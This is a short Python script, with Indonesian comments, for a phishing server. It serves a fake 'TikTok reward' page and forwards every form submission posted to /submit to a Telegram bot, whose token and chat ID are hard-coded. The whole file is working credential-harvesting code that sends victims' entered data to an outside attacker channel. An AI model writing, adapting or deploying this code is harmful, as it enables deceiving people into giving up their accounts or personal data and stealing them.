from http.server import HTTPServer, SimpleHTTPRequestHandler
import urllib.parse
import requests
import os

# === CONFIG TELEGRAM ===
TOKEN = "8550335254:AAGIPpTk3B8yEW6kCqGZkCzfTWHpXywpYdY"  # GANTI JIKA PERLU
CHAT_ID = 7607797449  # GANTI JIKA PERLU
TELEGRAM_API = f"https://api.telegram.org/bot8550335254:AAGIPpTk3B8yEW6kCqGZkCzfTWHpXywpYdY/sendMessage"

class Handler(SimpleHTTPRequestHandler):
    def do_GET(self):
        if self.path == '/' or self.path == '/index.html':
            self.send_response(200)
            self.send_header('Content-type', 'text/html')
            self.end_headers()
            with open("reward/index.html", "rb") as f:
                self.wfile.write(f.read())
        else:
            file_path = "reward" + self.path
            if os.path.exists(file_path):
                self.send_response(200)
                mime_type = 'image/png' if file_path.endswith('.png') else 'text/html'
                self.send_header('Content-type', mime_type)
                self.end_headers()
                with open(file_path, "rb") as f:
                    self.wfile.write(f.read())
            else:
                self.send_response(404)
                self.end_headers()

    def do_POST(self):
        if self.path == '/submit':
            length = int(self.headers['Content-Length'])
            body = self.rfile.read(length).decode()
            data = urllib.parse.unquote_plus(body).split('=')[1]
            print(f"DATA MASUK: {data}")  # Debug
            
            # Kirim ke Telegram
            try:
                response = requests.post(TELEGRAM_API, data={'chat_id': CHAT_ID, 'text': data})
                if response.status_code == 200:
                    print("PESAN TERKIRIM KE TELEGRAM!")
                else:
                    print(f"ERROR: {response.text}")
            except Exception as e:
                print(f"ERROR KONEKSI: {e}")
            
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b"OK")

print("REWARD SIAP! BUKA https://tiktok-reward.mooo.com")
HTTPServer(('', 8080), Handler).serve_forever()